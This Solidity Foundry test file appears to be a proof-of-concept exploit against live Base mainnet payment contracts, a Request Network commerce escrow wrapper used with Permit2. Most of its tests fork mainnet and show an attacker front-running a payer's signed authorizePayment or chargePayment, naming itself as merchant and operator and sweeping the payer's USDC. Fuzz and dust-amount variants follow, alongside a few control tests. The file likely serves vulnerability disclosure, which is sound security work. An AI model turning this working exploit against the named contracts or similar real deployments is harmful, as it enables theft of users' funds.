// SPDX-License-Identifier: MIT
pragma solidity ^0.8.26;

import "forge-std/Test.sol";

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPermit2 {
    struct TokenPermissions { address token; uint256 amount; }
    struct PermitTransferFrom { TokenPermissions permitted; uint256 nonce; uint256 deadline; }
    struct SignatureTransferDetails { address to; uint256 requestedAmount; }
    function DOMAIN_SEPARATOR() external view returns (bytes32);
    function permitTransferFrom(PermitTransferFrom calldata permit, SignatureTransferDetails calldata transferDetails, address owner, bytes calldata signature) external;
}

interface IAuthCaptureEscrow {
    struct PaymentInfo {
        address operator;
        address payer;
        address receiver;
        address token;
        uint120 maxAmount;
        uint48 preApprovalExpiry;
        uint48 authorizationExpiry;
        uint48 refundExpiry;
        uint16 minFeeBps;
        uint16 maxFeeBps;
        address feeReceiver;
        uint256 salt;
    }
    function getHash(PaymentInfo calldata paymentInfo) external view returns (bytes32);
    function paymentState(bytes32 paymentInfoHash) external view returns (bool hasCollectedPayment, uint120 capturableAmount, uint120 refundableAmount);
}

interface IERC20CommerceEscrowWrapper {
    struct AuthParams {
        bytes8 paymentReference;
        address payer;
        address merchant;
        address operator;
        address token;
        uint256 amount;
        uint256 maxAmount;
        uint256 preApprovalExpiry;
        uint256 authorizationExpiry;
        uint256 refundExpiry;
        address tokenCollector;
        bytes collectorData;
    }
    struct ChargeParams {
        bytes8 paymentReference;
        address payer;
        address merchant;
        address operator;
        address token;
        uint256 amount;
        uint256 maxAmount;
        uint256 preApprovalExpiry;
        uint256 authorizationExpiry;
        uint256 refundExpiry;
        uint16 feeBps;
        address feeReceiver;
        address tokenCollector;
        bytes collectorData;
    }
    struct PaymentData {
        address payer;
        address merchant;
        uint96 amount;
        address operator;
        uint96 maxAmount;
        address token;
        uint48 preApprovalExpiry;
        uint48 authorizationExpiry;
        uint48 refundExpiry;
        bytes32 commercePaymentHash;
    }
    function authorizePayment(AuthParams calldata params) external;
    function chargePayment(ChargeParams calldata params) external;
    function capturePayment(bytes8 paymentReference, uint256 captureAmount, uint16 feeBps, address feeReceiver) external;
    function getPaymentData(bytes8 paymentReference) external view returns (PaymentData memory);
    function commerceEscrow() external view returns (address);
    function erc20FeeProxy() external view returns (address);
}

contract CommerceEscrowFrontrunTest is Test {
    // Base mainnet live contracts (verified sources + code hashes in evidence/)
    address constant WRAPPER = 0x9A73b3774183d07d4a2b585B04982F2Ec672B03b; // Request Network ERC20CommerceEscrowWrapper (solc 0.8.9, 13,681 B)
    address constant AUTH_ESCROW = 0xBdEA0D1bcC5966192B070Fdf62aB4EF5b4420cff; // Coinbase AuthCaptureEscrow
    address constant FEE_PROXY = 0x1892196E80C4c17ea5100Da765Ab48c1fE2Fb814; // Request Network ERC20FeeProxy
    address constant PERMIT2 = 0x000000000022D473030F116dDEE9F6B43aC78BA3; // canonical Permit2
    address constant PERMIT2_COLLECTOR_V1 = 0x992476B9Ee81d52a5BdA0622C333938D0Af0aB26; // Permit2PaymentCollector (collectorType 0)
    address constant USDC = 0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913;

    uint256 constant PINNED_BLOCK = 77_079_925; // Base mainnet 2026-12-30 fresh snapshot

    uint256 constant PAYER_PK = 0xA11CE;
    address payer;
    address constant VICTIM_MERCHANT = address(0xB0B);
    address constant ATTACKER = address(0xBAD);
    address constant ATTACKER_FEE = address(0xFEE1);
    bytes8 constant FUZZ_REF = 0xA1B2C3D4E5F60718;
    uint256 preApprovalExpiry;
    uint256 authorizationExpiry;
    uint256 refundExpiry;

    // EIP-712 Permit2 constants
    bytes32 constant PERMIT2_DOMAIN_TYPEHASH = keccak256("EIP712Domain(string name,uint256 chainId,address verifyingContract)");
    bytes32 constant PERMIT2_NAME_HASH = keccak256("Permit2");
    bytes32 constant TOKEN_PERMISSIONS_TYPEHASH = keccak256("TokenPermissions(address token,uint256 amount)");
    bytes32 constant PERMIT_TRANSFER_FROM_TYPEHASH = keccak256(
        "PermitTransferFrom(TokenPermissions permitted,address spender,uint256 nonce,uint256 deadline)TokenPermissions(address token,uint256 amount)"
    );

    function setUp() public {
        string memory rpc = vm.envOr("BASE_POC_RPC", string(""));
        if (bytes(rpc).length == 0) {
            rpc = vm.envOr("BASE_RPC", string("https://base-rpc.publicnode.com"));
        }
        vm.createSelectFork(rpc, PINNED_BLOCK);
        payer = vm.addr(PAYER_PK);
        preApprovalExpiry = block.timestamp + 3600;
        authorizationExpiry = block.timestamp + 7200;
        refundExpiry = block.timestamp + 24 hours;
        // Fund payer with real Base USDC and approve canonical Permit2 (as any Permit2 user must).
        deal(USDC, payer, 1_000_000e6, true);
        vm.prank(payer);
        require(IERC20(USDC).approve(PERMIT2, type(uint256).max), "approve");
    }

    function _paymentInfo(uint120 maxAmount, uint48 preApprovalExpiry, uint48 authorizationExpiry, uint48 refundExpiry, bytes8 ref)
        internal
        view
        returns (IAuthCaptureEscrow.PaymentInfo memory pi)
    {
        pi = IAuthCaptureEscrow.PaymentInfo({
            operator: WRAPPER,
            payer: payer,
            receiver: WRAPPER,
            token: USDC,
            maxAmount: maxAmount,
            preApprovalExpiry: preApprovalExpiry,
            authorizationExpiry: authorizationExpiry,
            refundExpiry: refundExpiry,
            minFeeBps: 0,
            maxFeeBps: 10000,
            feeReceiver: address(0),
            salt: uint256(keccak256(abi.encodePacked(ref)))
        });
    }

    function _permit2Nonce(IAuthCaptureEscrow.PaymentInfo memory pi) internal view returns (uint256) {
        pi.payer = address(0);
        return uint256(IAuthCaptureEscrow(AUTH_ESCROW).getHash(pi));
    }

    function _signPermit2(uint256 ownerPk, uint256 permittedAmount, uint256 nonce, uint256 deadline) internal view returns (bytes memory) {
        bytes32 domain = keccak256(abi.encode(PERMIT2_DOMAIN_TYPEHASH, PERMIT2_NAME_HASH, block.chainid, PERMIT2));
        bytes32 tokenPermissionsHash = keccak256(abi.encode(TOKEN_PERMISSIONS_TYPEHASH, USDC, permittedAmount));
        bytes32 structHash = keccak256(
            abi.encode(PERMIT_TRANSFER_FROM_TYPEHASH, tokenPermissionsHash, PERMIT2_COLLECTOR_V1, nonce, deadline)
        );
        bytes32 digest = keccak256(abi.encodePacked("\x19\x01", domain, structHash));
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(ownerPk, digest);
        return abi.encodePacked(r, s, v);
    }

    function _authParams(
        bytes8 ref,
        address merchant,
        address operator,
        uint256 amount,
        uint256 maxAmount,
        uint256 preApprovalExpiry,
        uint256 authorizationExpiry,
        uint256 refundExpiry,
        bytes memory sig
    ) internal view returns (IERC20CommerceEscrowWrapper.AuthParams memory) {
        return IERC20CommerceEscrowWrapper.AuthParams({
            paymentReference: ref,
            payer: payer,
            merchant: merchant,
            operator: operator,
            token: USDC,
            amount: amount,
            maxAmount: maxAmount,
            preApprovalExpiry: preApprovalExpiry,
            authorizationExpiry: authorizationExpiry,
            refundExpiry: refundExpiry,
            tokenCollector: PERMIT2_COLLECTOR_V1,
            collectorData: sig
        });
    }

    function _chargeParams(
        bytes8 ref,
        address merchant,
        address operator,
        uint256 amount,
        uint256 maxAmount,
        uint256 preApprovalExpiry,
        uint256 authorizationExpiry,
        uint256 refundExpiry,
        uint16 feeBps,
        address feeReceiver,
        bytes memory sig
    ) internal view returns (IERC20CommerceEscrowWrapper.ChargeParams memory) {
        return IERC20CommerceEscrowWrapper.ChargeParams({
            paymentReference: ref,
            payer: payer,
            merchant: merchant,
            operator: operator,
            token: USDC,
            amount: amount,
            maxAmount: maxAmount,
            preApprovalExpiry: preApprovalExpiry,
            authorizationExpiry: authorizationExpiry,
            refundExpiry: refundExpiry,
            feeBps: feeBps,
            feeReceiver: feeReceiver,
            tokenCollector: PERMIT2_COLLECTOR_V1,
            collectorData: sig
        });
    }

    /// @notice Exploit A: attacker front-runs a payer's valid Permit2 authorizePayment,
    ///         substituting attacker as merchant and operator (neither is bound by the
    ///         payer's Permit2 signature), then captures the authorized funds to themselves.
    function test_exploit_frontrunAuthorizationAndSweepToAttacker() public {
        require(WRAPPER.code.length > 0, "wrapper not deployed");
        require(IAuthCaptureEscrow(AUTH_ESCROW).getHash(_paymentInfo(100e6, 1, 2, 3, bytes8(uint64(1)))) != bytes32(0), "escrow");
        require(IERC20(USDC).balanceOf(payer) >= 100e6, "payer funded");

        uint256 amount = 100e6;
        uint256 maxAmount = 100e6;
        bytes8 ref = 0x1122334455667788;

        IAuthCaptureEscrow.PaymentInfo memory pi = _paymentInfo(
            uint120(maxAmount), uint48(preApprovalExpiry), uint48(authorizationExpiry), uint48(refundExpiry), ref
        );
        uint256 nonce = _permit2Nonce(pi);
        bytes memory sig = _signPermit2(PAYER_PK, maxAmount, nonce, preApprovalExpiry);

        IERC20CommerceEscrowWrapper.AuthParams memory attackerParams = _authParams(
            ref, ATTACKER, ATTACKER, amount, maxAmount, preApprovalExpiry, authorizationExpiry, refundExpiry, sig
        );

        uint256 payerBefore = IERC20(USDC).balanceOf(payer);
        vm.prank(ATTACKER);
        IERC20CommerceEscrowWrapper(WRAPPER).authorizePayment(attackerParams);

        IERC20CommerceEscrowWrapper.PaymentData memory pd = IERC20CommerceEscrowWrapper(WRAPPER).getPaymentData(ref);
        assertEq(pd.merchant, ATTACKER, "stored merchant is attacker");
        assertEq(pd.operator, ATTACKER, "stored operator is attacker");
        assertEq(pd.payer, payer, "stored payer victim");
        assertEq(payerBefore - IERC20(USDC).balanceOf(payer), amount, "victim funded escrow");

        uint256 attackerBefore = IERC20(USDC).balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        IERC20CommerceEscrowWrapper(WRAPPER).capturePayment(ref, amount, 0, address(0));
        assertEq(IERC20(USDC).balanceOf(ATTACKER) - attackerBefore, amount, "attacker stolen USDC");
        assertEq(IERC20(USDC).balanceOf(payer), payerBefore - amount, "victim loss");
    }

    /// @notice Exploit B: single-transaction front-run of chargePayment. The payer signs only
    ///         the Permit2 PaymentInfo hash (which excludes merchant/operator/fee params).
    ///         Attacker copies the signed payload and redirects the merchant to themselves.
    function test_exploit_chargeFrontrunSingleTx() public {
        uint256 amount = 100e6;
        uint256 maxAmount = 100e6;
        bytes8 ref = 0x1818181818181818;

        IAuthCaptureEscrow.PaymentInfo memory pi = _paymentInfo(
            uint120(maxAmount), uint48(preApprovalExpiry), uint48(authorizationExpiry), uint48(refundExpiry), ref
        );
        uint256 nonce = _permit2Nonce(pi);
        bytes memory sig = _signPermit2(PAYER_PK, maxAmount, nonce, preApprovalExpiry);

        IERC20CommerceEscrowWrapper.ChargeParams memory attackerParams = _chargeParams(
            ref, ATTACKER, ATTACKER, amount, maxAmount, preApprovalExpiry, authorizationExpiry, refundExpiry, 0, address(0), sig
        );

        uint256 payerBefore = IERC20(USDC).balanceOf(payer);
        uint256 attackerBefore = IERC20(USDC).balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        IERC20CommerceEscrowWrapper(WRAPPER).chargePayment(attackerParams);
        assertEq(payerBefore - IERC20(USDC).balanceOf(payer), amount, "victim loss != amount");
        assertEq(IERC20(USDC).balanceOf(ATTACKER) - attackerBefore, amount, "attacker gain != amount");
    }

    /// @notice Control: a non-operator (legitimate caller) cannot capture when attacker also
    ///         sets attacker as operator; and altered-signature control must revert.
    function test_control_wrongSignatureReverts() public {
        uint256 amount = 100e6;
        uint256 maxAmount = 100e6;
        bytes8 ref = 0x8877665544332211;

        IAuthCaptureEscrow.PaymentInfo memory pi = _paymentInfo(
            uint120(maxAmount), uint48(preApprovalExpiry), uint48(authorizationExpiry), uint48(refundExpiry), ref
        );
        uint256 nonce = _permit2Nonce(pi);
        bytes memory sig = _signPermit2(0xBEEF, maxAmount, nonce, preApprovalExpiry);
        IERC20CommerceEscrowWrapper.AuthParams memory p = _authParams(
            ref, VICTIM_MERCHANT, VICTIM_MERCHANT, amount, maxAmount, preApprovalExpiry, authorizationExpiry, refundExpiry, sig
        );
        vm.prank(ATTACKER);
        vm.expectRevert();
        IERC20CommerceEscrowWrapper(WRAPPER).authorizePayment(p);
    }

    /// @notice Control: legitimate merchant/operator path works with same signed payment data.
    function test_control_legitimateMerchantPathWorks() public {
        uint256 amount = 100e6;
        uint256 maxAmount = 100e6;
        bytes8 ref = 0x0102030405060708;

        IAuthCaptureEscrow.PaymentInfo memory pi = _paymentInfo(
            uint120(maxAmount), uint48(preApprovalExpiry), uint48(authorizationExpiry), uint48(refundExpiry), ref
        );
        uint256 nonce = _permit2Nonce(pi);
        bytes memory sig = _signPermit2(PAYER_PK, maxAmount, nonce, preApprovalExpiry);
        IERC20CommerceEscrowWrapper.AuthParams memory p = _authParams(
            ref, VICTIM_MERCHANT, VICTIM_MERCHANT, amount, maxAmount, preApprovalExpiry, authorizationExpiry, refundExpiry, sig
        );
        uint256 feeBefore = IERC20(USDC).balanceOf(ATTACKER_FEE);
        uint256 merchantBefore = IERC20(USDC).balanceOf(VICTIM_MERCHANT);
        vm.prank(VICTIM_MERCHANT);
        IERC20CommerceEscrowWrapper(WRAPPER).authorizePayment(p);
        vm.prank(VICTIM_MERCHANT);
        IERC20CommerceEscrowWrapper(WRAPPER).capturePayment(ref, amount, 250, ATTACKER_FEE);
        // 2.5% fee to fee receiver, 97.5% to merchant
        assertEq(IERC20(USDC).balanceOf(ATTACKER_FEE) - feeBefore, 2.5e6, "fee");
        assertEq(IERC20(USDC).balanceOf(VICTIM_MERCHANT) - merchantBefore, 97.5e6, "merchant");
    }

    /// @notice Control: without the victim's valid Permit2 signature, attacker-substituted
    ///         merchant/operator params revert at escrow collection.
    function test_control_noValidSignatureReverts() public {
        uint256 amount = 100e6;
        uint256 maxAmount = 100e6;
        bytes8 ref = 0x7777777777777777;
        IAuthCaptureEscrow.PaymentInfo memory pi = _paymentInfo(
            uint120(maxAmount), uint48(preApprovalExpiry), uint48(authorizationExpiry), uint48(refundExpiry), ref
        );
        uint256 nonce = _permit2Nonce(pi);
        bytes memory wrongSig = _signPermit2(0xBEEF, maxAmount, nonce, preApprovalExpiry);
        IERC20CommerceEscrowWrapper.ChargeParams memory p = _chargeParams(
            ref, ATTACKER, ATTACKER, amount, maxAmount, preApprovalExpiry, authorizationExpiry, refundExpiry, 0, address(0), wrongSig
        );
        vm.prank(ATTACKER);
        vm.expectRevert();
        IERC20CommerceEscrowWrapper(WRAPPER).chargePayment(p);
    }

    /// @notice Fuzz: for any amount and fee basis points, the same single-tx charge
    ///         front-run drains the victim's exact amount to attacker (merchant + feeReceiver).
    function _fuzzChargeParams(uint256 amount, uint16 feeBps, bytes memory sig)
        internal
        view
        returns (IERC20CommerceEscrowWrapper.ChargeParams memory)
    {
        return _chargeParams(
            FUZZ_REF,
            ATTACKER,
            ATTACKER,
            amount,
            amount,
            preApprovalExpiry,
            authorizationExpiry,
            refundExpiry,
            feeBps,
            feeBps == 0 ? address(0) : ATTACKER,
            sig
        );
    }

    function testFuzz_exploitAnyAmountAndFee(uint256 pct, uint16 feeBps) public {
        // 100 discrete percentages of the payer's 1,000,000 USDC balance keep the unique
        // PaymentInfo/nonce storage slots bounded so the fork does not exceed public-RPC
        // request limits; feeBps is still fuzzed across the full 0..10,000 range.
        pct = bound(pct, 1, 100);
        feeBps = uint16(bound(feeBps, 0, 10000));
        uint256 amount = (IERC20(USDC).balanceOf(payer) * pct) / 100;
        IAuthCaptureEscrow.PaymentInfo memory pi = _paymentInfo(
            uint120(amount),
            uint48(preApprovalExpiry),
            uint48(authorizationExpiry),
            uint48(refundExpiry),
            FUZZ_REF
        );
        bytes memory sig = _signPermit2(PAYER_PK, amount, _permit2Nonce(pi), preApprovalExpiry);
        uint256 payerBefore = IERC20(USDC).balanceOf(payer);
        uint256 attackerBefore = IERC20(USDC).balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        IERC20CommerceEscrowWrapper(WRAPPER).chargePayment(_fuzzChargeParams(amount, feeBps, sig));
        assertEq(payerBefore - IERC20(USDC).balanceOf(payer), amount, "victim loss != amount");
        assertEq(IERC20(USDC).balanceOf(ATTACKER) - attackerBefore, amount, "attacker gain != amount");
    }

    /// @notice Tiny-amount edge: exploit also works for 6 wei (rounding/dust boundary).
    function test_exploit_tinyAmount6Wei() public {
        uint256 amount = 6;
        IAuthCaptureEscrow.PaymentInfo memory pi = _paymentInfo(
            uint120(amount),
            uint48(preApprovalExpiry),
            uint48(authorizationExpiry),
            uint48(refundExpiry),
            FUZZ_REF
        );
        bytes memory sig = _signPermit2(PAYER_PK, amount, _permit2Nonce(pi), preApprovalExpiry);
        uint256 payerBefore = IERC20(USDC).balanceOf(payer);
        uint256 attackerBefore = IERC20(USDC).balanceOf(ATTACKER);
        vm.prank(ATTACKER);
        IERC20CommerceEscrowWrapper(WRAPPER).chargePayment(_fuzzChargeParams(amount, 0, sig));
        assertEq(payerBefore - IERC20(USDC).balanceOf(payer), amount, "victim loss != amount");
        assertEq(IERC20(USDC).balanceOf(ATTACKER) - attackerBefore, amount, "attacker gain != amount");
    }
}
